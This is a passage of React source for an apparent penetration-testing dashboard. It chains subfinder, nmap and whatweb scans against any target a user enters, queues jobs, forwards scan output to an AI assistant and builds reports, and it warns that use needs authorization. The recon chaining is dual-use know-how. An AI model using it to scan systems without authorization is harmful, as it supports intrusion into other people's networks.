                    <span style={{fontSize:9,color:'#334455',letterSpacing:1,whiteSpace:'nowrap'}}>TARGET:</span>
                    <input
                      value={toolTarget}
                      onChange={e=>setToolTarget(e.target.value)}
                      placeholder="IP address / hostname / URL / CIDR range (e.g. 192.168.1.1)"
                      style={{flex:1,background:BG3,border:`1px solid ${toolTarget?t.color+'66':BORDER}`,color:'#c8d8e8',padding:'5px 10px',borderRadius:4,fontSize:10,fontFamily:'monospace',outline:'none'}}
                    />
                    <button onClick={()=>setToolTarget('')} style={{background:'transparent',border:`1px solid ${BORDER}`,color:'#334455',padding:'4px 8px',borderRadius:4,cursor:'pointer',fontSize:9}}>✕</button>
                  </div>
                  {/* Auto-action toggles + quick actions */}
                  <div style={{display:'flex',gap:6,marginTop:8,alignItems:'center',flexWrap:'wrap'}}>
                    {/* Auto AI toggle */}
                    <button
                      onClick={()=>{const v=!autoAI;setAutoAI(v);localStorage.setItem('hermes_autoai',v);}}
                      title="When ON: AI automatically analyses every scan result"
                      style={{
                        display:'flex',alignItems:'center',gap:4,padding:'4px 8px',borderRadius:4,cursor:'pointer',fontSize:8,
                        fontFamily:'monospace',letterSpacing:0.5,border:`1px solid ${autoAI?'#00ff8866':'#1a2840'}`,
                        background: autoAI?'#001a0a':'#050709', color: autoAI?'#00ff88':'#334455',
                        transition:'all .2s',
                      }}>
                      🧠 AUTO AI {autoAI?'ON':'OFF'}
                    </button>
                    {/* Auto Telegram toggle */}
                    <button
                      onClick={()=>{const v=!autoTelegram;setAutoTelegram(v);localStorage.setItem('hermes_autotg',v);}}
                      title="When ON: Telegram receives a summary after every scan"
                      style={{
                        display:'flex',alignItems:'center',gap:4,padding:'4px 8px',borderRadius:4,cursor:'pointer',fontSize:8,
                        fontFamily:'monospace',letterSpacing:0.5,border:`1px solid ${autoTelegram?'#00cfff66':'#1a2840'}`,
                        background: autoTelegram?'#000d1a':'#050709', color: autoTelegram?'#00cfff':'#334455',
                        transition:'all .2s',
                      }}>
                      ✈️ AUTO TG {autoTelegram?'ON':'OFF'}
                    </button>
                    {/* Full recon chain */}
                    {toolTarget && (
                      <button
                        onClick={()=>{
                          // Run subfinder → nmap quick → whatweb in sequence
                          const sfCmd = `subfinder -d ${toolTarget} -all`;
                          const nmCmd = `nmap -sV -F ${toolTarget}`;
                          const wwCmd = `whatweb -v ${toolTarget}`;
                          runPreset(sfCmd, 'Recon Chain: Subfinder');
                          setTimeout(()=>runPreset(nmCmd,'Recon Chain: Nmap'), 3200);
                          setTimeout(()=>runPreset(wwCmd,'Recon Chain: WhatWeb'), 6600);
                        }}
                        style={{
                          display:'flex',alignItems:'center',gap:4,padding:'4px 8px',borderRadius:4,cursor:'pointer',fontSize:8,
                          fontFamily:'monospace',letterSpacing:0.5,border:'1px solid #ffaa0066',
                          background:'#1a0a00',color:'#ffaa00',marginLeft:'auto',
                        }}>
                        ⚡ FULL RECON CHAIN
                      </button>
                    )}
                  </div>
                  <div style={{fontSize:8,color:'#1a2840',marginTop:4,fontFamily:'monospace'}}>
                    ⚠ Only use on systems you own or have written authorization to test. Unauthorized pentesting is illegal.
                  </div>
                </div>

                {/* Two-panel: preset commands LEFT, terminal output RIGHT */}
                <div style={{flex:1,display:'flex',overflow:'hidden'}}>

                  {/* Preset commands */}
                  <div style={{width:260,borderRight:`1px solid ${BORDER}`,display:'flex',flexDirection:'column',overflow:'hidden',flexShrink:0}}>
                    <div style={{padding:'6px 10px',borderBottom:`1px solid ${BORDER}`,fontSize:9,color:'#334455',letterSpacing:2,fontFamily:'monospace',flexShrink:0}}>
                      ⚡ PRESET COMMANDS {cmds.length===0&&'(custom tool)'}
                    </div>
                    {cmds.length===0 ? (
                      <div style={{flex:1,display:'flex',alignItems:'center',justifyContent:'center',color:'#1a2840',fontSize:10,fontFamily:'monospace',textAlign:'center',padding:20}}>
                        Use the command<br/>bar below to run<br/>custom commands
                      </div>
                    ) : (
                      <div style={{flex:1,overflowY:'auto',padding:'4px 6px'}}>
                        {cmds.map(cmd=>(
                          <div key={cmd.n} style={{marginBottom:4}}>
                            <button
                              onClick={()=>runPreset(typeof cmd.cmd==='function'?cmd.cmd(toolTarget||'<target>'):cmd.cmd)}
                              disabled={!toolTarget}
                              style={{
                                width:'100%',textAlign:'left',padding:'7px 10px',
                                background: toolTarget ? BG2 : '#050709',
                                border:`1px solid ${toolTarget?BORDER:'#0d1525'}`,
                                borderLeft:`3px solid ${toolTarget?t.color+'66':'#1a2840'}`,
                                color: toolTarget ? '#c8d8e8' : '#223344',
                                borderRadius:4,cursor: toolTarget?'pointer':'not-allowed',fontSize:10,
                                fontFamily:'monospace',display:'flex',alignItems:'center',gap:8,
                                transition:'all .1s',
                              }}
                            >
                              <span style={{color:'#334455',fontSize:9,minWidth:16}}>{cmd.n}.</span>
                              <span style={{flex:1}}>
                                <div style={{fontSize:10,marginBottom:1}}>{cmd.label}</div>
                                <div style={{fontSize:8,color:'#334455',lineHeight:1.3}}>{cmd.desc}</div>
                              </span>
                              <span style={{fontSize:7,color:t.color+'88',background:t.color+'11',padding:'1px 5px',borderRadius:3,letterSpacing:0.5,flexShrink:0}}>{cmd.tag}</span>
                            </button>
                          </div>
                        ))}
                      </div>
                    )}
                    {!toolTarget && cmds.length>0 && (
                      <div style={{padding:'6px 10px',borderTop:`1px solid ${BORDER}`,fontSize:8,color:'#334455',fontFamily:'monospace',flexShrink:0}}>
                        ↑ Enter a target above to enable commands
                      </div>
                    )}
                  </div>

                  {/* Terminal output + command input */}
                  <div style={{flex:1,display:'flex',flexDirection:'column',overflow:'hidden'}}>
                    <div style={{padding:'4px 10px',borderBottom:`1px solid ${BORDER}`,fontSize:9,color:'#334455',letterSpacing:2,fontFamily:'monospace',flexShrink:0,display:'flex',justifyContent:'space-between'}}>
                      <span>TERMINAL OUTPUT</span>
                      <button onClick={()=>setToolOutput(o=>({...o,[t.id]:[]}))} style={{background:'transparent',border:'none',color:'#334455',cursor:'pointer',fontSize:8,letterSpacing:1}}>CLEAR</button>
                    </div>
                    <div style={{flex:1,overflowY:'auto',padding:10,fontFamily:'monospace',fontSize:10,lineHeight:1.9,background:'#030508'}}>
                      {out.length===0 ? (
                        <div style={{color:'#1a2840',textAlign:'center',paddingTop:30,lineHeight:2.5}}>
                          <div style={{fontSize:22,marginBottom:8}}>{t.icon}</div>
                          <div>Enter a target IP/URL above</div>
                          <div>then click a preset command</div>
                          <div style={{fontSize:9,color:'#111a22',marginTop:8}}>or type a custom command below</div>
                        </div>
                      ) : out.map((line,i)=>(
                        <div key={i} style={{color:
                          line.startsWith('[+]')?'#00ff88':
                          line.startsWith('[!]')?'#ff8800':
                          line.startsWith('[*]')?'#00cfff':
                          line.startsWith('[-]')?'#ff4466':
                          '#445566'
                        }}>{line}</div>
                      ))}
                    </div>
                    {/* Custom command bar */}
                    <div style={{padding:'8px 10px',borderTop:`1px solid ${BORDER}`,background:BG2,flexShrink:0,display:'flex',gap:6}}>
                      <span style={{color:'#00ff88',fontFamily:'monospace',fontSize:11,lineHeight:'28px',flexShrink:0}}>$</span>
                      <input
                        value={toolCmdInput}
                        onChange={e=>setToolCmdInput(e.target.value)}
                        onKeyDown={e=>e.key==='Enter'&&runCustom()}
                        placeholder={`${t.name.toLowerCase()} --help  (press Enter to run)`}
                        style={{flex:1,background:'transparent',border:'none',color:'#c8d8e8',fontFamily:'monospace',fontSize:10,outline:'none'}}
                      />
                      <button onClick={runCustom} style={{background:'transparent',border:`1px solid ${BORDER}`,color:'#00ff88',padding:'3px 10px',borderRadius:4,cursor:'pointer',fontSize:9,letterSpacing:1,fontFamily:'monospace'}}>RUN</button>
                      {out.length>0 && (
                        <button onClick={()=>{
                          const job={
                            id:jobCounter.current++,type:'custom',label:`${t.name} custom`,
                            icon:t.icon,tool:t.id,target:toolTarget,
                            cmd:toolCmdInput||`${t.id} run`,notes:'From tool panel',
                            status:JOB_STATUS.DONE,created:new Date().toLocaleTimeString(),
                            started:new Date().toLocaleTimeString(),finished:new Date().toLocaleTimeString(),
                            output:[...out],est:'manual',
                          };
                          setJobs(j=>[...j,job]);
                          setWorkTab('jobs');
                          setActiveTool(null);
                          showToast(`✅ Output saved to Job Queue`,'#00ff88');
                        }} style={{background:'transparent',border:`1px solid #00cfff44`,color:'#00cfff',padding:'3px 10px',borderRadius:4,cursor:'pointer',fontSize:9,letterSpacing:1,fontFamily:'monospace'}}>💾 SAVE</button>
                      )}
                    </div>
                  </div>
                </div>
              </div>
            );
          })()}

          {/* ── WORK TABS (hidden when tool panel is open) ── */}
          {/* ── JOB QUEUE TAB ── */}
          {!activeTool && workTab==='jobs' && (
            <div style={{flex:1,display:'flex',flexDirection:'column',overflow:'hidden'}}>

              {/* Add Job Form */}
              <div style={{padding:'10px 12px',borderBottom:`1px solid ${BORDER}`,background:BG2,flexShrink:0}}>
                <div style={{fontSize:9,color:'#334455',letterSpacing:2,marginBottom:8,fontFamily:'monospace'}}>ADD JOB</div>
                <div style={{display:'grid',gridTemplateColumns:'1fr 1fr',gap:6,marginBottom:6}}>
                  <select value={jobForm.type} onChange={e=>setJobForm(f=>({...f,type:e.target.value}))}
                    style={{background:BG3,border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'5px 8px',borderRadius:4,fontSize:10,fontFamily:'monospace'}}>
                    {JOB_TYPES.map(j=>(
                      <option key={j.id} value={j.id}>{j.icon} {j.label} ({j.est})</option>
                    ))}
                  </select>
                  <input
                    placeholder="Target IP / URL / domain"
                    value={jobForm.target}
                    onChange={e=>setJobForm(f=>({...f,target:e.target.value}))}
                    onKeyDown={e=>e.key==='Enter'&&addJob()}
                    style={{background:BG3,border:`1px solid ${BORDER}`,color:'#c8d8e8',padding:'5px 8px',borderRadius:4,fontSize:10,fontFamily:'monospace',outline:'none'}}
                  />
                </div>
                {jobForm.type==='custom' && (
                  <input
                    placeholder="Custom command (e.g. nmap -A 192.168.1.1)"
                    value={jobForm.custom}
                    onChange={e=>setJobForm(f=>({...f,custom:e.target.value}))}
                    style={{width:'100%',boxSizing:'border-box',background:BG3,border:`1px solid #ffaa0044`,color:'#ffaa00',padding:'5px 8px',borderRadius:4,fontSize:10,fontFamily:'monospace',marginBottom:6,outline:'none'}}
                  />
                )}
                <div style={{display:'flex',gap:6}}>
                  <input
                    placeholder="Notes (optional — scope, auth, context)"
                    value={jobForm.notes}
                    onChange={e=>setJobForm(f=>({...f,notes:e.target.value}))}
                    style={{flex:1,background:BG3,border:`1px solid ${BORDER}`,color:'#778899',padding:'5px 8px',borderRadius:4,fontSize:10,fontFamily:'monospace',outline:'none'}}
                  />
                  <button onClick={addJob} style={{background:'linear-gradient(135deg,#00cfff33,#7c4dff33)',border:'1px solid #00cfff66',color:'#00cfff',padding:'5px 14px',borderRadius:4,cursor:'pointer',fontSize:10,letterSpacing:1,fontFamily:'monospace',fontWeight:700}}>
                    + ADD
                  </button>
                </div>
                <div style={{fontSize:8,color:'#1a2840',marginTop:4,fontFamily:'monospace'}}>
                  ⚠ Only test on systems you own or have written authorization to test.
                </div>
              </div>

              {/* Job list + output panel */}
              <div style={{flex:1,display:'flex',overflow:'hidden'}}>

                {/* Job list */}
                <div style={{width:220,borderRight:`1px solid ${BORDER}`,overflowY:'auto',flexShrink:0}}>
                  {jobs.length===0 && (
                    <div style={{padding:20,textAlign:'center',color:'#1a2840',fontFamily:'monospace',fontSize:10,lineHeight:1.8}}>
                      <div style={{fontSize:28,marginBottom:8}}>📋</div>
                      No jobs yet<br/>Add a target above<br/>to get started
                    </div>
                  )}
                  {jobs.map(job=>{
                    const sc = {
                      [JOB_STATUS.QUEUED]:'#ffaa00',
                      [JOB_STATUS.RUNNING]:'#00cfff',
                      [JOB_STATUS.DONE]:'#00ff88',
                      [JOB_STATUS.FAILED]:'#ff4466',
                    }[job.status]||'#445566';
                    return (
                      <div key={job.id}
                        onClick={()=>setSelectedJob(job.id===selectedJob?null:job.id)}
                        style={{
                          padding:'8px 10px', cursor:'pointer',
                          borderBottom:`1px solid ${BORDER}`,
                          background: selectedJob===job.id ? '#0d1830' : 'transparent',
                          borderLeft:`3px solid ${sc}`,
                        }}
                      >
                        <div style={{display:'flex',justifyContent:'space-between',alignItems:'center',marginBottom:2}}>
                          <div style={{fontSize:10,color:'#c8d8e8',fontFamily:'monospace'}}>
                            <span style={{marginRight:5}}>{job.icon}</span>#{job.id}
                          </div>
                          <div style={{display:'flex',alignItems:'center',gap:4}}>
                            {job.status===JOB_STATUS.RUNNING && <span style={{width:5,height:5,borderRadius:'50%',background:'#00cfff',boxShadow:'0 0 4px #00cfff',display:'inline-block'}}/>}
                            <span style={{fontSize:8,color:sc,letterSpacing:1}}>{job.status}</span>
                          </div>
                        </div>
                        <div style={{fontSize:9,color:'#778899',marginBottom:2,overflow:'hidden',textOverflow:'ellipsis',whiteSpace:'nowrap'}}>{job.label}</div>
                        <div style={{fontSize:9,color:'#00cfff',overflow:'hidden',textOverflow:'ellipsis',whiteSpace:'nowrap'}}>{job.target||'custom'}</div>
                        <div style={{fontSize:8,color:'#334455',marginTop:4,display:'flex',gap:6}}>
                          {job.status===JOB_STATUS.QUEUED && (
                            <button onClick={e=>{e.stopPropagation();runJob(job.id);}}
                              style={{background:'transparent',border:'1px solid #00ff8866',color:'#00ff88',padding:'2px 8px',borderRadius:3,cursor:'pointer',fontSize:8,letterSpacing:1}}>
                              ▶ RUN
                            </button>
                          )}
                          {job.status===JOB_STATUS.DONE && (
                            <button onClick={e=>{e.stopPropagation();exportJobResults(job);}}
                              style={{background:'transparent',border:'1px solid #00cfff44',color:'#00cfff',padding:'2px 6px',borderRadius:3,cursor:'pointer',fontSize:8,letterSpacing:1}}>
                              ⬇ SAVE
                            </button>
                          )}
                          {job.status===JOB_STATUS.DONE && (
                            <button onClick={e=>{e.stopPropagation();setAiPrompt(`I ran "${job.cmd}" on ${job.target}. Here are the results:\n\n${job.output.join('\n')}\n\nPlease analyse these findings, explain what was discovered, and provide security recommendations.`);setWorkTab('ai');}}
                              style={{background:'transparent',border:'1px solid #00ff8844',color:'#00ff88',padding:'2px 6px',borderRadius:3,cursor:'pointer',fontSize:8,letterSpacing:1}}>
                              🧠 AI
                            </button>
                          )}
                          <button onClick={e=>{e.stopPropagation();removeJob(job.id);if(selectedJob===job.id)setSelectedJob(null);}}
                            style={{background:'transparent',border:'1px solid #ff446633',color:'#ff4466',padding:'2px 6px',borderRadius:3,cursor:'pointer',fontSize:8,marginLeft:'auto'}}>
                            ✕
                          </button>
                        </div>
                      </div>
                    );
                  })}
                </div>

                {/* Output panel */}
                <div style={{flex:1,display:'flex',flexDirection:'column',overflow:'hidden'}}>
                  {selectedJob ? (() => {
                    const job = jobs.find(j=>j.id===selectedJob);
                    if(!job) return null;
                    const sc = {[JOB_STATUS.QUEUED]:'#ffaa00',[JOB_STATUS.RUNNING]:'#00cfff',[JOB_STATUS.DONE]:'#00ff88',[JOB_STATUS.FAILED]:'#ff4466'}[job.status];
                    return (
                      <>
                        {/* Job header */}
                        <div style={{padding:'8px 12px',borderBottom:`1px solid ${BORDER}`,background:BG2,flexShrink:0}}>
                          <div style={{display:'flex',justifyContent:'space-between',alignItems:'center',marginBottom:4}}>
                            <div style={{fontSize:11,color:'#c8d8e8',fontFamily:'monospace',fontWeight:700}}>{job.icon} {job.label} #{job.id}</div>
                            <div style={{fontSize:8,color:sc,letterSpacing:1,background:sc+'22',border:`1px solid ${sc}44`,padding:'2px 8px',borderRadius:8}}>{job.status}</div>
                          </div>
                          <div style={{fontSize:9,color:'#445566',fontFamily:'monospace',marginBottom:2}}>
                            Target: <span style={{color:'#00cfff'}}>{job.target||'custom'}</span>
                            {job.notes && <> &nbsp;·&nbsp; Notes: <span style={{color:'#778899'}}>{job.notes}</span></>}
                          </div>
                          <div style={{fontSize:8,color:'#1a2840',fontFamily:'monospace',wordBreak:'break-all'}}>$ {job.cmd}</div>
                          {(job.started||job.finished) && (
                            <div style={{fontSize:8,color:'#334455',marginTop:3}}>
                              {job.started && <>Started: {job.started}</>}
                              {job.finished && <> &nbsp;·&nbsp; Finished: {job.finished}</>}
                              {job.finished && <> &nbsp;·&nbsp; <span style={{color:'#00ff88'}}>Est: {job.est}</span></>}
                            </div>
                          )}
                        </div>
                        {/* Terminal output */}
                        <div style={{flex:1,overflowY:'auto',padding:10,fontFamily:'monospace',fontSize:10,lineHeight:1.8,background:'#030508'}}>
                          {job.output.length===0 && job.status===JOB_STATUS.QUEUED && (
                            <div style={{color:'#1a2840',textAlign:'center',paddingTop:30}}>
                              Click ▶ RUN to execute this job
                            </div>
                          )}
                          {job.output.map((line,i)=>(
                            <div key={i} style={{color:
                              line.startsWith('[+]') ? '#00ff88' :
                              line.startsWith('[!]') ? '#ff8800' :
                              line.startsWith('[*]') ? '#00cfff' :
                              line.startsWith('[-]') ? '#ff4466' :
                              '#445566'
                            }}>
                              {line}
                            </div>
                          ))}
                          {job.status===JOB_STATUS.RUNNING && (
                            <div style={{color:'#00cfff',animation:'blink 1s infinite'}}>█</div>
                          )}
                        </div>
                        {/* Action bar */}
                        {job.status===JOB_STATUS.DONE && (
                          <div style={{padding:'8px 12px',borderTop:`1px solid ${BORDER}`,background:BG2,display:'flex',gap:6,flexShrink:0}}>
                            <button onClick={()=>exportJobResults(job)}
                              style={{background:'#001520',border:'1px solid #00cfff44',color:'#00cfff',padding:'4px 12px',borderRadius:4,cursor:'pointer',fontSize:9,fontFamily:'monospace',letterSpacing:1}}>
                              ⬇ SAVE OUTPUT
                            </button>
                            <button onClick={()=>{setAiPrompt(`I ran "${job.cmd}" on ${job.target}. Results:\n\n${job.output.join('\n')}\n\nAnalyse findings, explain vulnerabilities found, and give security recommendations.`);setWorkTab('ai');}}
                              style={{background:'#001208',border:'1px solid #00ff8844',color:'#00ff88',padding:'4px 12px',borderRadius:4,cursor:'pointer',fontSize:9,fontFamily:'monospace',letterSpacing:1}}>
                              🧠 ASK AI TO ANALYSE
                            </button>
                            <button onClick={()=>{
                              const f = {
                                title: `${job.label} on ${job.target}`,
                                severity:'MEDIUM', tool: job.tool||'Manual',
                                target: job.target, description: job.output.join('\n'),
                                recommendation:'', mitre:'', evidence:'', cvss:'', cve:'',
                              };
                              setReportFindings(rf=>[...rf,f]);
                              showToast('✅ Added to report findings!','#00ff88');
                            }} style={{background:'#1a0820',border:'1px solid #ff88cc44',color:'#ff88cc',padding:'4px 12px',borderRadius:4,cursor:'pointer',fontSize:9,fontFamily:'monospace',letterSpacing:1}}>
                              📋 ADD TO REPORT
                            </button>
                          </div>
                        )}
                      </>
                    );
                  })() : (
                    <div style={{flex:1,display:'flex',alignItems:'center',justifyContent:'center',flexDirection:'column',gap:8,color:'#1a2840'}}>
                      <div style={{fontSize:28}}>⬅</div>
                      <div style={{fontFamily:'monospace',fontSize:10,color:'#334455'}}>Select a job to view output</div>
                    </div>
                  )}
                </div>
              </div>
            </div>
          )}

          {/* ── COMMANDS TAB ── */}
          {!activeTool && workTab==='launcher' && (
            <div style={{flex:1,overflow:'hidden',display:'flex',flexDirection:'column'}}>
              <CommandLibrary
                onAddJob={(jobData) => {
                  const job = {
                    id: jobCounter.current++,
                    type: jobData.type,
                    label: jobData.label,
                    icon: jobData.icon,
                    tool: jobData.tool,
                    target: jobData.target,
                    cmd: jobData.cmd,
                    notes: jobData.notes,
                    status: JOB_STATUS.QUEUED,
                    created: new Date().toLocaleTimeString(),
                    started: null,
                    finished: null,
                    output: [],
                    est: jobData.est,
                  };
                  setJobs(j=>[...j, job]);
                  addLog(`[JOB] Queued: ${jobData.label} → ${jobData.target||'custom'}`);
                  setWorkTab('jobs');
                }}
              />
            </div>
          )}

          {/* ── AI TAB ── */}
          {!activeTool && workTab==='ai' && (
            <div style={{flex:1,overflow:'hidden',display:'flex',flexDirection:'column'}}>
              <AIAssistant
                onOpenSettings={()=>setShowAISettings(true)}
                externalPrompt={aiPrompt}
                onExternalPromptConsumed={()=>setAiPrompt(null)}
              />
            </div>
          )}
        </div>

        {/* ── RIGHT SIDEBAR — Scan Results History ─────────── */}
        <div style={{background:'#070a14',borderLeft:`1px solid ${BORDER}`,display:'flex',flexDirection:'column',overflow:'hidden'}}>

          {/* Header */}
          <div style={{background:'#080c18',padding:'8px 10px',borderBottom:`1px solid ${BORDER}`,display:'flex',justifyContent:'space-between',alignItems:'center',flexShrink:0}}>
            <div style={{display:'flex',alignItems:'center',gap:6}}>
              <span style={{fontSize:11}}>📊</span>
              <div style={{fontSize:9,color:'#00cfff',letterSpacing:2,fontFamily:'monospace',fontWeight:700}}>SCAN RESULTS</div>
              {scanResults.length>0 && (
                <div style={{background:'#00cfff22',border:'1px solid #00cfff44',borderRadius:10,padding:'1px 6px',fontSize:8,color:'#00cfff',fontFamily:'monospace'}}>
                  {scanResults.length}
                </div>
              )}
            </div>
            {scanResults.length>0 && (
              <button onClick={()=>{setScanResults([]);setSelectedResult(null);}}
                style={{background:'transparent',border:`1px solid ${BORDER}`,color:'#334455',padding:'2px 6px',borderRadius:3,cursor:'pointer',fontSize:8,letterSpacing:1,fontFamily:'monospace'}}>
                CLEAR
              </button>
            )}
          </div>

          {/* Expanded result view */}
          {selectedResult && (() => {
            const r = scanResults.find(x=>x.id===selectedResult);
            if(!r) return null;
            const findings = r.lines.filter(l=>l.startsWith('[+')).length;
            const warnings = r.lines.filter(l=>l.startsWith('[!')).length;
            return (
              <div style={{flexShrink:0,borderBottom:`1px solid ${BORDER}`,maxHeight:'55%',display:'flex',flexDirection:'column'}}>
                {/* Result header */}
                <div style={{background:r.color+'11',padding:'6px 10px',borderBottom:`1px solid ${r.color}22`,display:'flex',justifyContent:'space-between',alignItems:'center',flexShrink:0}}>
                  <div style={{display:'flex',alignItems:'center',gap:6}}>
                    <span style={{fontSize:12}}>{r.icon}</span>
                    <div>
                      <div style={{fontSize:9,color:r.color,fontFamily:'monospace',fontWeight:700}}>{r.tool}</div>
                      <div style={{fontSize:8,color:'#445566',fontFamily:'monospace'}}>{r.target} · {r.time}</div>
                    </div>
                  </div>
                  <button onClick={()=>setSelectedResult(null)}
                    style={{background:'transparent',border:'none',color:'#334455',cursor:'pointer',fontSize:12,lineHeight:1,padding:2}}>✕</button>
                </div>
                {/* Stats row */}
                <div style={{display:'flex',gap:0,borderBottom:`1px solid ${BORDER}`,flexShrink:0}}>
                  {[['FINDINGS',findings,'#00ff88'],['WARNINGS',warnings,'#ffaa00'],['LINES',r.lines.length,'#00cfff']].map(([lbl,val,col])=>(
                    <div key={lbl} style={{flex:1,padding:'4px 0',textAlign:'center',borderRight:`1px solid ${BORDER}`}}>
                      <div style={{fontSize:11,fontWeight:700,color:col,fontFamily:'monospace'}}>{val}</div>
                      <div style={{fontSize:7,color:'#334455',letterSpacing:1}}>{lbl}</div>
                    </div>
                  ))}
                </div>
                {/* Output lines */}
                <div style={{flex:1,overflowY:'auto',padding:8,fontFamily:'monospace',fontSize:8,lineHeight:1.7,scrollbarWidth:'thin',scrollbarColor:'#1a2840 transparent'}}>
                  {r.lines.map((line,i)=>(
                    <div key={i} style={{
                      color: line.startsWith('[+]')?'#00ff88': line.startsWith('[!]')?'#ffaa00': line.startsWith('[*]')?'#00cfff': line.startsWith('$')?r.color: '#445566',
                      wordBreak:'break-all',
                    }}>{line}</div>
                  ))}
                </div>
                {/* Action buttons */}
                <div style={{display:'flex',gap:4,padding:'6px 8px',borderTop:`1px solid ${BORDER}`,flexShrink:0}}>
                  {/* AI Analysis button */}
                  <button
                    onClick={()=>{
                      const prompt = `I ran a ${r.tool} scan on target "${r.target}" using the command: ${r.cmd}\n\nHere are the results:\n\n${r.lines.join('\n')}\n\nPlease analyze these results and tell me:\n1. What vulnerabilities or security issues were found?\n2. What is the severity/risk level?\n3. What are the recommended next steps?\n4. Are there any follow-up scans I should run?`;
                      setAiPrompt(prompt);
                      setActiveTool(null);
                      setWorkTab('ai');
                    }}
                    style={{flex:1,background:'#0a1200',border:'1px solid #00ff8855',color:'#00ff88',padding:'5px 4px',borderRadius:4,cursor:'pointer',fontSize:8,letterSpacing:0.5,fontFamily:'monospace',fontWeight:700}}>
                    🧠 AI ANALYSE
                  </button>
                  {/* Save .txt */}
                  <button
                    onClick={()=>{
                      const blob = new Blob([`HERMES CYBER SUITE — SCAN RESULT\n${'='.repeat(50)}\nTool:    ${r.tool}\nTarget:  ${r.target}\nCommand: ${r.cmd}\nTime:    ${r.date} ${r.time}\n${'='.repeat(50)}\n\n${r.lines.join('\n')}`], {type:'text/plain'});
                      const a = document.createElement('a');
                      a.href = URL.createObjectURL(blob);
                      a.download = `${r.tool}_${r.target.replace(/[^a-z0-9]/gi,'_')}_${r.date.replace(/\//g,'-')}.txt`;
                      a.click();
                    }}
                    style={{flex:1,background:'#0a0f1a',border:`1px solid ${BORDER}`,color:'#445566',padding:'5px 4px',borderRadius:4,cursor:'pointer',fontSize:8,letterSpacing:0.5,fontFamily:'monospace'}}>
                    ⬇ SAVE .TXT
                  </button>
                  {/* Add to report */}
                  <button
                    onClick={()=>{
                      const finding = {
                        id: Date.now(),
                        title: `${r.tool} — ${r.target}`,
                        severity: r.lines.some(l=>l.includes('CRITICAL')||l.includes('KEY FOUND')||l.includes('SESSION OPENED'))?'CRITICAL': r.lines.some(l=>l.includes('[!]'))?'HIGH':'MEDIUM',
                        description: `${r.tool} scan on ${r.target} using: ${r.cmd}`,
                        evidence: r.lines.filter(l=>l.startsWith('[+')||l.startsWith('[!')).join('\n'),
                        recommendation:'Review findings and patch identified vulnerabilities.',
                      };
                      setReportFindings(f=>[...f, finding]);
                      setShowReport(true);
                      addLog(`[REPORT] Added ${r.tool} finding for ${r.target}`);
                    }}
                    style={{flex:1,background:'#0a0518',border:'1px solid #7c4dff44',color:'#b39ddb',padding:'5px 4px',borderRadius:4,cursor:'pointer',fontSize:8,letterSpacing:0.5,fontFamily:'monospace'}}>
                    📋 REPORT
                  </button>
                </div>
              </div>
            );
          })()}

          {/* Results list */}
          <div style={{flex:1,overflowY:'auto',scrollbarWidth:'thin',scrollbarColor:'#1a2840 transparent'}}>
            {scanResults.length===0 ? (
              <div style={{padding:20,textAlign:'center'}}>
                <div style={{fontSize:28,marginBottom:10,opacity:0.3}}>📊</div>
                <div style={{fontSize:9,color:'#1a2840',fontFamily:'monospace',lineHeight:1.8}}>
                  No scans yet.<br/>
                  Select a tool →<br/>
                  Set a target →<br/>
                  Run a command
                </div>
              </div>
            ) : scanResults.map(r=>{
              const isSelected = selectedResult===r.id;
              const findings = r.lines.filter(l=>l.startsWith('[+')).length;
              const warnings = r.lines.filter(l=>l.startsWith('[!')).length;
              return (
                <div key={r.id}
                  onClick={()=>setSelectedResult(isSelected?null:r.id)}
                  style={{
                    padding:'8px 10px',
                    borderBottom:`1px solid ${BORDER}`,
                    cursor:'pointer',
                    background: isSelected ? r.color+'0d' : 'transparent',
                    borderLeft:`3px solid ${isSelected?r.color:'transparent'}`,
                    transition:'all .15s',
                  }}
                >
                  <div style={{display:'flex',alignItems:'center',gap:6,marginBottom:4}}>
                    <span style={{fontSize:11}}>{r.icon}</span>
                    <div style={{flex:1,minWidth:0}}>
                      <div style={{fontSize:9,color:r.color,fontFamily:'monospace',fontWeight:700,letterSpacing:0.5}}>{r.label||r.tool}</div>
                      <div style={{fontSize:8,color:'#445566',fontFamily:'monospace',overflow:'hidden',textOverflow:'ellipsis',whiteSpace:'nowrap'}}>{r.target||'—'}</div>
                    </div>
                    <div style={{fontSize:7,color:'#334455',fontFamily:'monospace',textAlign:'right',flexShrink:0}}>
                      {r.time}
                    </div>
                  </div>
                  <div style={{display:'flex',gap:6}}>
                    {findings>0 && <span style={{fontSize:7,background:'#00ff8811',border:'1px solid #00ff8822',color:'#00ff88',borderRadius:3,padding:'1px 5px',fontFamily:'monospace'}}>+{findings} found</span>}
                    {warnings>0 && <span style={{fontSize:7,background:'#ffaa0011',border:'1px solid #ffaa0022',color:'#ffaa00',borderRadius:3,padding:'1px 5px',fontFamily:'monospace'}}>⚠{warnings} warn</span>}
                  </div>
                </div>
              );
            })}
          </div>

          {/* Stats strip */}
          <div style={{borderTop:`1px solid ${BORDER}`,padding:'6px 10px',display:'flex',justifyContent:'space-around',flexShrink:0}}>
            {[['RUN','#00cfff',counts.running],['OK','#00ff88',counts.installed],['WAIT','#ffaa00',counts.pending],['ERR','#ff4466',counts.failed]].map(([l,c,v])=>(
              <div key={l} style={{textAlign:'center'}}>
                <div style={{fontSize:13,fontWeight:700,color:c,fontFamily:'monospace'}}>{v}</div>
                <div style={{fontSize:7,color:'#334455',letterSpacing:1}}>{l}</div>
              </div>
            ))}
          </div>
        </div>
      </div>

      {/* THREAT INTELLIGENCE FEED */}
      <ThreatFeed />

      {/* REPORT PANEL */}
      {showReport && (
        <div style={{background:BG2,borderTop:`2px solid #7c4dff`,padding:24}}>
          <div style={{maxWidth:900,margin:'0 auto'}}>
            <div style={{display:'flex',alignItems:'center',justifyContent:'space-between',marginBottom:20,flexWrap:'wrap',gap:12}}>
              <div>
                <div style={{fontSize:16,color:'#b39ddb',fontWeight:700,letterSpacing:2}}>📋 PENTEST REPORT GENERATOR</div>
                <div style={{fontSize:10,color:'#445566',marginTop:4}}>Fill in engagement details and findings, then download a professional HTML report</div>
              </div>
              <button onClick={()=>downloadReport(reportFindings,engagementDetails)}
                style={{background:'linear-gradient(135deg,#7c4dff,#b39ddb)',border:'none',color:'#fff',padding:'10px 20px',borderRadius:6,cursor:'pointer',fontSize:12,fontWeight:700,letterSpacing:1}}>
                ⬇ DOWNLOAD REPORT
              </button>
            </div>

            {/* Engagement Details */}
            <div style={{background:BG3,border:`1px solid ${BORDER}`,borderRadius:8,padding:16,marginBottom:16}}>
